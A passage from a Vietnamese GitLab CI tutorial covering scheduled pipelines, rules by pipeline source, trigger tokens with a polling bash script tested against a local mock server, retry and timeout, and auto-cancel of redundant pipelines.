    if (khop(phut, t.getUTCMinutes()) &amp;&amp; khop(gio, t.getUTCHours()) &amp;&amp; khop(thu, t.getUTCDay())) khopLich.push(t);
  }
  const t = khopLich[0];
  const trongNgay = khopLich.filter((x) =&gt; x.getUTCDate() === t.getUTCDate());
  const tao = new Date(Math.ceil(t / (NHIP * 60000)) * NHIP * 60000);
  console.log(&#96;&#36;{l.ten} [&#36;{l.cron}] múi +&#36;{l.mui}&#96;);
  console.log(&#96;  lần đầu: &#36;{ghi(t)} giờ địa phương = &#36;{ghi(new Date(t - l.mui * 3600000))} UTC&#96;);
  console.log(&#96;  bộ lập lịch nhặt sớm nhất lúc &#36;{ghi(tao)}&#96;);
  console.log(&#96;  &#36;{trongNgay.length} lần/ngày&#96; + (trongNgay.length &gt; TRAN ? &#96; &gt; trần &#36;{TRAN} của gói Free&#96; : ''));
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — số liệu theo docs.gitlab.com/user/gitlab_com
smoke đêm [0 2 * * *] múi +7
  lần đầu: T2 02:00 giờ địa phương = CN 19:00 UTC
  bộ lập lịch nhặt sớm nhất lúc T2 02:00
  1 lần/ngày
kiểm đầu giờ làm [7 8 * * 1-5] múi +7
  lần đầu: T2 08:07 giờ địa phương = T2 01:07 UTC
  bộ lập lịch nhặt sớm nhất lúc T2 08:10
  1 lần/ngày
kiểm liên tục [*/30 * * * *] múi +7
  lần đầu: T2 00:00 giờ địa phương = CN 17:00 UTC
  bộ lập lịch nhặt sớm nhất lúc T2 00:00
  48 lần/ngày &gt; trần 24 của gói Free</div>
<p>Ba điều thấy được: 02:00 giờ Việt Nam là 19:00 UTC <strong>hôm trước</strong>; phút 07 phải đợi tới nhịp phút 10; lịch 30 phút một lần vượt trần gói Free. Mô phỏng giả định bộ lập lịch nhặt đúng ở nhịp đầu tiên; thực tế hàng đợi còn có thể trễ thêm. Nó cũng chỉ hiểu các dạng cron có trong ba lịch này.</p>

<h3>Job nào chạy khi tới lịch</h3>
<p>Pipeline theo lịch đọc cùng một tệp CI. Muốn job chỉ chạy đêm thì dùng <code>rules</code> với <code>$CI_PIPELINE_SOURCE == "schedule"</code> như <code>smoke-dem</code>. Muốn job <strong>không</strong> chạy đêm (deploy chẳng hạn) thì loại ra như <code>deploy-thu</code>. Lưu thành <code>05-nguon.mjs</code>:</p>
<pre><code class="language-javascript">// MÔ PHỎNG: cùng một tệp CI, mỗi nguồn tạo pipeline thì có job nào.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/jobs/job_rules');
const doc = () =&gt; yaml.load(fs.readFileSync(new URL('labflow.gitlab-ci.yml', import.meta.url), 'utf8'));

// chỉ hiểu đúng ba phép có trong tệp này: ==, != và &amp;&amp;
const dung = (bieuThuc, v) =&gt; bieuThuc.split('&amp;&amp;').every((m) =&gt; {
  const gt = (x) =&gt; (x.startsWith('$') ? v[x.slice(1)] ?? '' : x.replaceAll('"', ''));
  const [trai, phep, phai] = m.trim().split(/&#92;s+/);
  if (!phep) return gt(trai) !== '';
  return phep === '==' ? gt(trai) === gt(phai) : gt(trai) !== gt(phai);
});
// luật khớp đầu tiên thắng; không khớp luật nào thì không có mặt
const qua = (rules, v) =&gt; {
  const r = rules.find((x) =&gt; !x.if || dung(x.if, v));
  return Boolean(r) &amp;&amp; r.when !== 'never';
};
function pipeline(ci, v) {
  if (!qua(ci.workflow.rules, v)) return '(không có pipeline)';
  return Object.entries(ci)
    .filter(([ten, j]) =&gt; j.script &amp;&amp; (!j.rules || qua(j.rules, v)))
    .map(([ten]) =&gt; ten).join(', ');
}

const main = { CI_COMMIT_BRANCH: 'main', CI_DEFAULT_BRANCH: 'main' };
const nguon = [
  ['push main', { ...main, CI_PIPELINE_SOURCE: 'push' }],
  ['lịch trên main', { ...main, CI_PIPELINE_SOURCE: 'schedule' }],
  ['trigger token', { ...main, CI_PIPELINE_SOURCE: 'trigger' }],
  ['lịch, main đang có MR mở', { ...main, CI_PIPELINE_SOURCE: 'schedule', CI_OPEN_MERGE_REQUESTS: 'x!1' }],
];
for (const [ten, v] of nguon) console.log(&#96;&#36;{ten}: &#36;{pipeline(doc(), v)}&#96;);

console.log('--- nếu xoá dòng cho phép "schedule" trong workflow:rules');
const sai = doc();
sai.workflow.rules = sai.workflow.rules.filter((r) =&gt; !r.if.includes('"schedule"'));
for (const [ten, v] of [nguon[1], nguon[3]]) console.log(&#96;&#36;{ten}: &#36;{pipeline(sai, v)}&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/jobs/job_rules
push main: test, test-tich-hop, deploy-thu
lịch trên main: test, test-tich-hop, smoke-dem
trigger token: test, test-tich-hop, deploy-thu
lịch, main đang có MR mở: test, test-tich-hop, smoke-dem
--- nếu xoá dòng cho phép "schedule" trong workflow:rules
lịch trên main: test, test-tich-hop, smoke-dem
lịch, main đang có MR mở: (không có pipeline)</div>
<p>Hai dòng cuối là bẫy thật: luật "nhánh đang có merge request mở thì không tạo pipeline nhánh" (chống pipeline đôi, bài 6.4) sẽ nuốt luôn pipeline theo lịch, nếu bạn không đặt dòng cho phép <code>schedule</code> <strong>đứng trước</strong> nó. Không có pipeline thì cũng không có gì đỏ. Mô phỏng chỉ hiểu <code>==</code>, <code>!=</code>, <code>&amp;&amp;</code> và không xét <code>rules:changes</code>.</p>
<p>Nếu bạn có nhiều lịch cần làm việc khác nhau, có thể gắn một biến cho mỗi lịch rồi so trong <code>rules</code>. Biến của lịch là pipeline variable, nên có thể bị chặn bởi thiết lập vai trò tối thiểu đã nói ở bài 7.4; đọc lỗi GitLab báo trước khi nới quyền.</p>
<p><strong>Lịch không chạy thì im lặng.</strong> Trong sự cố GitLab.com ngày 31/01/2017, nhiều cơ chế sao lưu hoá ra không chạy được như mọi người tưởng. Bài học cho việc hẹn giờ: đừng chỉ báo khi job đỏ, hãy có cách nhận ra "đã quá giờ mà chưa thấy kết quả xanh", và thỉnh thoảng mở trang Pipeline schedules xem lịch còn Active không.</p>

<h3>Trigger token và API: để hệ thống khác bấm nút</h3>
<p>Ví dụ: kho giao diện phát hành xong thì cần chạy lại smoke test của kho API. <strong>API</strong> là cửa để chương trình ra lệnh cho GitLab. Có ba loại "chìa" hay gặp:</p>
<table><thead><tr><th>Chìa</th><th>Gọi gì</th><th>CI_PIPELINE_SOURCE</th><th>Ghi chú</th></tr></thead><tbody>
<tr><td>Trigger token (Settings → CI/CD → Pipeline trigger tokens; cần Maintainer hoặc Owner)</td><td><code>POST /projects/:id/trigger/pipeline</code></td><td><code>trigger</code></td><td>Mang quyền của người dùng gắn với token; thu hồi bằng Revoke.</td></tr>
<tr><td><code>CI_JOB_TOKEN</code> (token tạm của một job đang chạy)</td><td>cùng đường dẫn trên, gọi từ job</td><td><code>pipeline</code></td><td>Project đích phải cho project gọi vào danh sách cho phép (allowlist).</td></tr>
<tr><td>Access token có scope (phạm vi quyền) <code>api</code></td><td><code>POST /projects/:id/pipeline</code></td><td><code>api</code></td><td>Quyền rộng hơn nhiều. Project access token trên GitLab.com cần gói trả phí.</td></tr>
</tbody></table>
<p>Hệ thống chỉ gửi được webhook (lời báo HTTP tự động), không tự thêm được trường form, thì buộc phải đặt token trong URL <code>/api/v4/projects/&lt;id&gt;/ref/&lt;nhánh&gt;/trigger/pipeline?token=…</code>; nội dung webhook nằm trong tệp mà biến <code>TRIGGER_PAYLOAD</code> trỏ tới. Cần gọi project khác ngay trong tệp CI thì từ khoá <code>trigger:</code> ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-1-needs-dag">bài 7.1</a> gọn hơn.</p>
<p>Gọi xong chưa phải là xong: lời đáp chỉ nói pipeline <strong>đã được tạo</strong>. Script phải hỏi trạng thái tới khi có kết quả, và có hạn chờ. Lưu thành <code>goi-pipeline.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Dùng: ./goi-pipeline.sh [nhánh]. Cần GITLAB_URL PROJECT_ID TRIGGER_TOKEN READ_TOKEN.
set -euo pipefail
: "&#36;{GITLAB_URL:?}" "&#36;{PROJECT_ID:?}" "&#36;{TRIGGER_TOKEN:?}" "&#36;{READ_TOKEN:?}"
nhanh="&#36;{1:-main}"
api="$GITLAB_URL/api/v4/projects/$PROJECT_ID"

# token đi qua stdin, không nằm trong danh sách đối số mà lệnh ps nhìn thấy
tao="$(printf '%s' "$TRIGGER_TOKEN" | curl -sS --fail-with-body --max-time 20 &#92;
  --form "token=&lt;-" --form "ref=$nhanh" "$api/trigger/pipeline")"
id="$(jq -er .id &lt;&lt;&lt;"$tao")"
echo "đã tạo pipeline $id trên $nhanh"

for _ in $(seq 1 "&#36;{SO_LAN:-60}"); do
  tt="$(printf 'PRIVATE-TOKEN: %s&#92;n' "$READ_TOKEN" |
    curl -sS --fail-with-body --max-time 20 --header @- "$api/pipelines/$id" | jq -er .status)"
  echo "trạng thái: $tt"
  case "$tt" in
    success) exit 0 ;;
    failed | canceled | skipped) exit 1 ;;
    manual) exit 2 ;;
  esac
  sleep "&#36;{NHIP:-10}"
done
echo "hết giờ chờ, pipeline vẫn chưa xong" &gt;&amp;2
exit 3</code></pre>
<p><code>--form "token=&lt;-"</code> bảo curl đọc giá trị từ đầu vào chuẩn (stdin), <code>--header @-</code> đọc header từ stdin. Nhờ vậy token không nằm trên dòng lệnh. Thử với một GitLab giả; lưu thành <code>08-trigger.mjs</code>:</p>
<pre><code class="language-javascript">// Chạy THẬT goi-pipeline.sh (curl, jq) với một GitLab GIẢ trên 127.0.0.1.
import http from 'node:http';
import { execFile } from 'node:child_process';
import { fileURLToPath } from 'node:url';

console.log('MÔ PHỎNG (máy chủ giả, không phải GitLab thật) — đường dẫn theo docs.gitlab.com/ci/triggers');
const CONG = 20401;
const kich = fileURLToPath(new URL('goi-pipeline.sh', import.meta.url));
let trangThai = [];
const may = http.createServer((req, res) =&gt; {
  let than = '';
  req.on('data', (d) =&gt; { than += d; });
  req.on('end', () =&gt; {
    const tra = (ma, o) =&gt; { res.writeHead(ma, { 'content-type': 'application/json' }); res.end(JSON.stringify(o)); };
    if (req.method === 'POST' &amp;&amp; req.url === '/api/v4/projects/42/trigger/pipeline') {
      const dung = than.includes('token-gia-de-goi');
      console.log(&#96;  [máy chủ] POST trigger, token &#36;{dung ? 'đúng' : 'sai'}&#96;);
      return dung ? tra(201, { id: 1001, status: 'created' }) : tra(404, { message: '404 Not Found' });
    }
    if (req.url === '/api/v4/projects/42/pipelines/1001' &amp;&amp; req.headers['private-token'] === 'token-gia-de-doc') {
      return tra(200, { id: 1001, status: trangThai.shift() ?? 'running' });
    }
    return tra(401, { message: '401 Unauthorized' });
  });
});
await new Promise((r) =&gt; may.listen(CONG, '127.0.0.1', r));

const goi = (them) =&gt; new Promise((r) =&gt; {
  execFile('bash', [kich, 'main'], {
    timeout: 15000,
    env: {
      PATH: process.env.PATH, GITLAB_URL: &#96;http://127.0.0.1:&#36;{CONG}&#96;, PROJECT_ID: '42',
      TRIGGER_TOKEN: 'token-gia-de-goi', READ_TOKEN: 'token-gia-de-doc', NHIP: '0', ...them,
    },
  }, (loi, out, err) =&gt; r({ ma: loi?.code ?? 0, chu: out + err }));
});

try {
  for (const [ten, chuoi, them] of [
    ['pipeline xanh', ['pending', 'running', 'success'], {}],
    ['pipeline đỏ', ['running', 'failed'], {}],
    ['chờ quá lâu', [], { SO_LAN: '2' }],
    ['token sai', [], { TRIGGER_TOKEN: 'sai' }],
  ]) {
    console.log(&#96;--- &#36;{ten}&#96;);
    trangThai = [...chuoi];
    const r = await goi(them);
    process.stdout.write(r.chu);
    console.log(&#96;mã thoát: &#36;{r.ma}&#96;);
  }
} finally {
  may.close();
}</code></pre>
<div class="out">MÔ PHỎNG (máy chủ giả, không phải GitLab thật) — đường dẫn theo docs.gitlab.com/ci/triggers
--- pipeline xanh
  [máy chủ] POST trigger, token đúng
đã tạo pipeline 1001 trên main
trạng thái: pending
trạng thái: running
trạng thái: success
mã thoát: 0
--- pipeline đỏ
  [máy chủ] POST trigger, token đúng
đã tạo pipeline 1001 trên main
trạng thái: running
trạng thái: failed
mã thoát: 1
--- chờ quá lâu
  [máy chủ] POST trigger, token đúng
đã tạo pipeline 1001 trên main
trạng thái: running
trạng thái: running
hết giờ chờ, pipeline vẫn chưa xong
mã thoát: 3
--- token sai
  [máy chủ] POST trigger, token sai
curl: (22) The requested URL returned error: 404
mã thoát: 22</div>
<p><code>curl</code> và <code>jq</code> ở đây chạy thật; phía máy chủ là giả, chỉ giữ đúng đường dẫn và vài trạng thái, bỏ qua quyền, giới hạn tần suất và mọi thứ khác. Chú ý dòng cuối: GitLab thật cũng có thể trả 404 khi dùng sai loại token, nên 404 không có nghĩa chắc chắn là "sai id project".</p>
<h4>Gửi kèm biến khi gọi trigger</h4>
<p>Hệ thống gọi thường cần nói thêm "chạy cho môi trường nào, phiên bản nào". Mỗi biến là một trường form dạng <code>--form "variables[TEN_BIEN]=gia_tri"</code>; nhiều biến thì lặp lại nhiều lần. Ví dụ gửi <code>SMOKE_TARGET=staging</code> (dùng lại các biến môi trường của mục C bên dưới; chưa chạy trong bài):</p>
<pre><code class="language-bash">printf '%s' "$TRIGGER_TOKEN" | curl -sS --fail-with-body --max-time 20 &#92;
  --form "token=&lt;-" --form "ref=main" &#92;
  --form "variables[SMOKE_TARGET]=staging" &#92;
  "$GITLAB_URL/api/v4/projects/$PROJECT_ID/trigger/pipeline"</code></pre>
<p>Trong pipeline, nó là một biến CI/CD bình thường: <code>rules</code> so giá trị để quyết job có mặt hay không, <code>script</code> đọc bằng <code>$SMOKE_TARGET</code>. Job minh hoạ dưới đây không nằm trong tệp CI của bài; muốn thử thì thêm vào cuối tệp:</p>
<pre><code class="language-yaml">smoke-theo-yeu-cau:
  stage: test
  rules:
    - if: $CI_PIPELINE_SOURCE == "trigger" &amp;&amp; $SMOKE_TARGET == "staging"
  script:
    - echo "smoke test target = $SMOKE_TARGET"</code></pre>
<p>Không gửi biến, hoặc gửi giá trị khác, thì job này không có trong pipeline. Nếu giá trị đến từ nguồn bạn không kiểm soát, dùng <code>--form-string</code> cho trường đó: với <code>--form</code>, giá trị bắt đầu bằng <code>@</code> hoặc <code>&lt;</code> bị curl hiểu là "đọc từ tệp".</p>
<div class="callout warn"><p><strong>Biến gửi kiểu này là pipeline variable.</strong> Nó đè biến cùng tên trong tệp YAML và trong thiết lập project, nên người cầm token đổi được hành vi của job. Thiết lập vai trò tối thiểu được dùng pipeline variable (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>) có thể chặn lời gọi, với lỗi "Insufficient permissions to set pipeline variables". Đừng tiện tay gửi bí mật qua đây: người có vai trò Maintainer hoặc Owner xem được giá trị ở trang job, và <code>script</code> in ra thì nó vào log. Bí mật nên nằm sẵn trong biến của project.</p></div>
<div class="callout danger"><p><strong>Góc kẻ xấu.</strong> Tài liệu GitLab cảnh báo token trigger bị lộ có thể bị dùng để ép một lượt deploy ngoài kế hoạch hoặc tìm cách lấy biến CI/CD. Nhìn tệp CI của bài: gọi trigger trên <code>main</code> là <code>deploy-thu</code> chạy. Phòng: cất token trong biến được che; không dán vào chat; mỗi hệ thống một token để thu hồi riêng; không để token có mặt trong mã giao diện web hay app.</p><p><strong>Token trong URL hay trong form?</strong></p><ul><li><strong>Script do bạn viết</strong> (như <code>goi-pipeline.sh</code>): gửi token bằng form, không ghép vào URL.</li><li><strong>Webhook của hệ thống khác:</strong> đây là ngoại lệ bắt buộc, vì token phải nằm trong URL <code>?token=…</code>. Khi đó <strong>coi cả URL là bí mật</strong>: nó có thể nằm trong log hay trang cấu hình của bên gửi. Tạo token riêng cho webhook đó, và Revoke ngay khi nghi lộ.</li></ul></div>

<h3>timeout và retry: bao giờ bỏ cuộc, bao giờ làm lại</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Runner</span><span class="lz-v">"Maximum job timeout" của runner là trần cứng, job không vượt được.</span></div>
<div class="lz-layer"><span class="lz-k">Job</span><span class="lz-v">timeout: 10 minutes. Được dài hơn mức của project, không được dài hơn trần của runner.</span></div>
<div class="lz-layer"><span class="lz-k">Project</span><span class="lz-v">Settings → CI/CD → General pipelines → Timeout, mặc định 60 phút; dùng khi job không ghi gì.</span></div>
</div>
<p>Một job treo (test chờ một cổng không bao giờ mở) sẽ giữ runner tới hết hạn, và các job khác phải xếp hàng. Đặt <code>timeout</code> sát thời gian thật cộng một khoảng dư.</p>
<p><code>retry</code> chạy lại job hỏng, tối đa 2 lần thêm, mặc định 0. <code>retry:when</code> chọn loại lỗi được chạy lại. <code>runner_system_failure</code> là máy chạy trục trặc, <code>api_failure</code> là lỗi giao tiếp với GitLab, <code>script_failure</code> là lệnh của bạn trả mã khác 0. Lưu thành <code>07-retry.mjs</code>:</p>
<pre><code class="language-javascript">// MÔ PHỎNG retry của job test, và phép tính: chạy lại che test chập chờn thế nào.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (retry)');
const ci = yaml.load(fs.readFileSync(new URL('labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
const { max, when } = ci.test.retry;

for (const lyDo of ['runner_system_failure', 'api_failure', 'script_failure']) {
  const lan = when.includes(lyDo) ? 1 + max : 1;
  console.log(&#96;&#36;{lyDo}: chạy tối đa &#36;{lan} lần&#96;);
}

console.log('--- giả định: một test hỏng ngẫu nhiên 1 lần trong 5, các lần độc lập');
const p = 0.2;
for (const them of [0, 1, 2]) {
  console.log(&#96;retry &#36;{them}: job đỏ với xác suất &#36;{(100 * p ** (them + 1)).toFixed(1)}%&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (retry)
runner_system_failure: chạy tối đa 3 lần
api_failure: chạy tối đa 3 lần
script_failure: chạy tối đa 1 lần
--- giả định: một test hỏng ngẫu nhiên 1 lần trong 5, các lần độc lập
retry 0: job đỏ với xác suất 20.0%
retry 1: job đỏ với xác suất 4.0%
retry 2: job đỏ với xác suất 0.8%</div>
<p>Phép tính dựa trên giả định ghi ngay trong output: 0,2 mũ 3 là 0,008. Test chập chờn gần như biến khỏi mắt bạn, nhưng lỗi vẫn còn đó. GitLab cũng có <code>retry:exit_codes</code> để chỉ chạy lại với một vài mã thoát. Bản GitLab mới còn tách thêm các loại lỗi hệ thống (ví dụ <code>runner_interrupted</code> từ 19.1); kiểm phiên bản máy chủ của bạn trước khi dùng.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — <code>retry: 2</code> cho mọi thứ.</strong> Viết gọn như vậy là chạy lại cả <code>script_failure</code>: bug thật tốn gấp ba thời gian, bug ngẫu nhiên thì trốn mất. Với job deploy, chạy lại tự động còn nguy hiểm hơn nếu script không chịu được việc chạy hai lần.</p></div>

<h3>Huỷ pipeline cũ khi có commit mới</h3>
<p>Bạn push ba lần trong năm phút. Hai pipeline đầu đang test mã đã lỗi thời, chiếm runner vô ích. Việc huỷ do ba thứ quyết định (thứ ba có giá trị mặc định):</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Thiết lập của project</span><span class="lz-d">Settings → CI/CD → General pipelines → bật "Auto-cancel redundant pipelines".</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">interruptible: true</span><span class="lz-d">Đánh dấu job nào bỏ dở được. Mặc định là false.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">workflow:auto_cancel</span><span class="lz-d">on_new_commit chọn cách huỷ; không ghi thì là conservative.</span></div>
</div>
<table><thead><tr><th>on_new_commit</th><th>Huỷ gì trong pipeline cũ</th></tr></thead><tbody>
<tr><td><code>conservative</code> (thận trọng)</td><td>Cả pipeline, nhưng chỉ khi chưa job <code>interruptible: false</code> nào bắt đầu.</td></tr>
<tr><td><code>interruptible</code></td><td>Chỉ các job <code>interruptible: true</code>.</td></tr>
<tr><td><code>none</code></td><td>Không huỷ.</td></tr>
</tbody></table>
<p>Lưu thành <code>06-huy.mjs</code>:</p>
<pre><code class="language-javascript">// MÔ PHỎNG: commit mới tới thì pipeline cũ bị huỷ những job nào.
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (workflow:auto_cancel)');
const ci = yaml.load(fs.readFileSync(new URL('labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
const JOB = ['test', 'test-tich-hop', 'deploy-thu'];   // pipeline của một lần push main

function huy(cheDo, tt, matDinh) {
  const ngat = (t) =&gt; ci[t].interruptible ?? matDinh ?? false;
  const conLai = JOB.filter((t) =&gt; tt[t] !== 'xong');
  if (cheDo === 'none') return [];
  if (cheDo === 'interruptible') return conLai.filter(ngat);
  // conservative: một job không-ngắt-được đã bắt đầu thì giữ cả pipeline
  const daChan = JOB.some((t) =&gt; tt[t] !== 'chờ' &amp;&amp; !ngat(t));
  return daChan ? [] : conLai;
}

const luc = [
  ['đang test', { test: 'chạy', 'test-tich-hop': 'chạy', 'deploy-thu': 'chờ' }],
  ['đang deploy', { test: 'xong', 'test-tich-hop': 'xong', 'deploy-thu': 'chạy' }],
  ['một test đã xong', { test: 'xong', 'test-tich-hop': 'chạy', 'deploy-thu': 'chờ' }],
];
const matDinh = ci.default.interruptible;
for (const cheDo of ['conservative', 'interruptible', 'none']) {
  console.log(&#96;== on_new_commit: &#36;{cheDo}&#96;);
  for (const [ten, tt] of luc) console.log(&#96;  &#36;{ten}: huỷ [&#36;{huy(cheDo, tt, matDinh).join(', ')}]&#96;);
}
console.log('== conservative, nhưng QUÊN default interruptible: true');
for (const [ten, tt] of luc) console.log(&#96;  &#36;{ten}: huỷ [&#36;{huy('conservative', tt, undefined).join(', ')}]&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (workflow:auto_cancel)
== on_new_commit: conservative
  đang test: huỷ [test, test-tich-hop, deploy-thu]
  đang deploy: huỷ []
  một test đã xong: huỷ [test-tich-hop, deploy-thu]
== on_new_commit: interruptible
  đang test: huỷ [test, test-tich-hop]
  đang deploy: huỷ []
  một test đã xong: huỷ [test-tich-hop]
== on_new_commit: none
  đang test: huỷ []
  đang deploy: huỷ []
  một test đã xong: huỷ []
== conservative, nhưng QUÊN default interruptible: true
  đang test: huỷ []
  đang deploy: huỷ []
  một test đã xong: huỷ []</div>
<p>Đây là mô phỏng một pipeline cũ trên cùng nhánh; nó không xét merge request pipeline hay pipeline con. Chạy lại bằng "New pipeline" cho cùng commit thì không có gì bị huỷ.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — bật auto-cancel mà không có gì bị huỷ.</strong> <code>interruptible</code> mặc định là <code>false</code>. Ở chế độ <code>conservative</code>, job đầu tiên vừa chạy là cả pipeline được "bảo vệ". Cách đúng: <code>default: interruptible: true</code>, rồi ghi <code>interruptible: false</code> cho đúng những job không được cắt ngang.</p></div>
<p><strong>Deploy thì không cắt ngang.</strong> Dừng giữa chừng lúc đổi container hay đổi schema CSDL để lại hệ thống nửa cũ nửa mới. <code>resource_group: staging</code> thêm lớp thứ hai: các job cùng nhóm không chạy đồng thời: một job chạy, các job còn lại chờ (mặc định không hứa chạy theo thứ tự tạo). Hệ quả: bản deploy <strong>cũ</strong> có thể chạy sau bản mới và đè lên nó. Cách chữa là đặt <code>process_mode: oldest_first</code> cho resource group (qua API của resource group, không viết trong YAML), hoặc bật "Prevent outdated deployment jobs" cho các job có <code>environment</code> (<code>deploy-thu</code> trong bài chưa khai); xem <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>. cuongthai.com đã trả giá cho chuyện này: ngày 03/07/2026 và 06/07/2026, các lượt deploy tự chạy đua nhau gây lỗi 500, rồi container chết <code>Exited (137)</code>. Xem thêm <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-3-deploy-vps">bài 8.3</a>.</p>

<h3>Đối chiếu ba nền</h3>
<table><thead><tr><th>Việc</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead><tbody>
<tr><td>CSDL tạm</td><td><code>services:</code></td><td>container phụ qua plugin Docker Pipeline (<code>withRun</code>)</td><td><code>services:</code></td></tr>
<tr><td>Hẹn giờ</td><td><code>on: schedule</code> trong tệp</td><td><code>triggers { cron(...) }</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-4-trigger">bài 2.4</a>)</td><td>trang Pipeline schedules, ngoài tệp</td></tr>
<tr><td>Gọi từ ngoài</td><td><code>workflow_dispatch</code>, <code>repository_dispatch</code></td><td>trigger từ xa, REST API</td><td>trigger token, Pipelines API</td></tr>
<tr><td>Hạn giờ, chạy lại</td><td><code>timeout-minutes</code>; không có khoá retry sẵn cho job (chạy lại bằng tay, hoặc dùng action/vòng lặp)</td><td><code>options { timeout(...); retry(2) }</code>: <code>retry(2)</code> là <strong>tổng</strong> 2 lần chạy (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">bài 2.2</a>)</td><td><code>timeout</code>, <code>retry</code>: <code>retry: 2</code> là chạy <strong>thêm</strong> 2 lần, tổng tối đa 3</td></tr>
<tr><td>Huỷ lượt cũ</td><td><code>concurrency: cancel-in-progress</code></td><td><code>disableConcurrentBuilds(abortPrevious: true)</code></td><td><code>interruptible</code> + <code>auto_cancel</code></td></tr>
</tbody></table>

<h3>Chạy thử từng bước trên GitLab của bạn</h3>
<p><strong>A. Test tích hợp.</strong> Trong thư mục <code>labflow</code>:</p>
<pre><code class="language-bash">cp ../b75/cho-db.sh ../b75/tich-hop.sql ci/
cp ../b75/labflow.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml ci
git update-index --chmod=+x ci/cho-db.sh
git commit -m "ci: test tich hop voi postgres"
git push</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner) — trên máy bạn, cần thấy:</strong> log của <code>test-tich-hop</code> có đoạn khởi động service, dòng "CSDL sẵn sàng ở lần thử thứ …" và NOTICE "OK: CSDL chặn lịch trùng". <strong>Đạt khi:</strong> job xanh; sửa <code>alias: db</code> thành tên khác mà giữ nguyên <code>DATABASE_URL</code> thì job đỏ ở <code>cho-db.sh</code>.</p></div>
<p><strong>B. Lịch.</strong> Tạo lịch trên <code>main</code> với mẫu <code>0 2 * * *</code>, múi giờ Hanoi, rồi bấm ▶.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab) — trên máy bạn, cần thấy:</strong> một pipeline mới có nhãn theo lịch, gồm <code>test</code>, <code>test-tich-hop</code>, <code>smoke-dem</code> và không có <code>deploy-thu</code>. <strong>Đạt khi:</strong> đúng ba job đó. Thử xong thì tắt ô kích hoạt hoặc xoá lịch.</p></div>
<p><strong>C. Trigger.</strong> Tạo một trigger token và một access token cá nhân scope <code>read_api</code> (đặt ngày hết hạn gần). Gõ trong <code>b75</code>; <code>read -rs</code> giấu những gì bạn dán:</p>
<pre><code class="language-bash">export GITLAB_URL=https://gitlab.com
export PROJECT_ID=123456   <span class="tok-comment"># đổi thành Project ID của bạn</span>
read -rs TRIGGER_TOKEN; export TRIGGER_TOKEN
read -rs READ_TOKEN; export READ_TOKEN
bash goi-pipeline.sh main; echo "mã thoát: $?"
unset TRIGGER_TOKEN READ_TOKEN</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không gọi GitLab) — trên máy bạn, cần thấy:</strong> dòng "đã tạo pipeline …", vài dòng trạng thái, và trên GitLab một pipeline nguồn trigger. <strong>Đạt khi:</strong> mã thoát 0 khi pipeline xanh. Xong thì Revoke trigger token và thu hồi access token.</p></div>
<p><strong>D. Huỷ.</strong> Bật "Auto-cancel redundant pipelines". Thêm tạm <code>- sleep 120</code> vào script của <code>test</code>, commit và push; đợi job bắt đầu chạy rồi push thêm một commit nữa.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab) — trên máy bạn, cần thấy:</strong> pipeline thứ nhất chuyển sang trạng thái canceled, pipeline thứ hai chạy. <strong>Đạt khi:</strong> đúng như vậy; xoá <code>interruptible: true</code> ở <code>default</code> rồi làm lại thì pipeline cũ chạy tiếp tới hết.</p></div>

<h3>cuongthai.com: cái nào đáng dùng</h3>
<div class="note-ct"><p>Hiện nay cuongthai.com deploy bằng script chạy tay; có một job dọn đĩa VPS chạy hằng tuần bằng GitHub Actions cron. Nếu chuyển sang GitLab: job dọn đĩa thành một pipeline schedule; <code>services:</code> đáng thêm ngay khi có test cần PostgreSQL thật; auto-cancel đáng bật vì rẻ. Trigger token thì chưa cần: một người, một kho, một VPS, không có hệ thống nào khác phải bấm nút thay. Việc chạy định kỳ <strong>bên trong ứng dụng</strong> (gửi nhắc lịch mượn thiết bị) cũng không thuộc về CI, đó là <a href="/courses/background-jobs/learn?lessonSlug=job-4-2-lap-lich">job lặp lại của backend</a>.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Test tích hợp dùng CSDL dùng-một-lần, ghim phiên bản ảnh giống production; chạy migration thật rồi mới test.</li>
<li>Lịch quan trọng do một tài khoản được đội quản lý đứng tên, có ghi trong runbook (sổ tay vận hành), và có cảnh báo khi quá giờ không có kết quả.</li>
<li>Mỗi hệ thống gọi vào có token riêng, được rà soát định kỳ và thu hồi khi không dùng.</li>
